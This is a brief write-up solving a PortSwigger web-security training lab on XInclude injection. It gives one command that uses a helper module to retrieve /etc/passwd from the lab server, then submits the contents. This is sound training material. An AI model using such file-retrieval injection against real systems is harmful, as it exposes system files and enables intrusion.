# Exploiting XInclude to retrieve files

https://portswigger.net/web-security/xxe/lab-xinclude-attack

## Exploit

1. `python -m lib.xxe.retrieve <lab-url> --vector xinclude --file file:///etc/passwd`
2. Submit the `/etc/passwd` contents shown in the response.
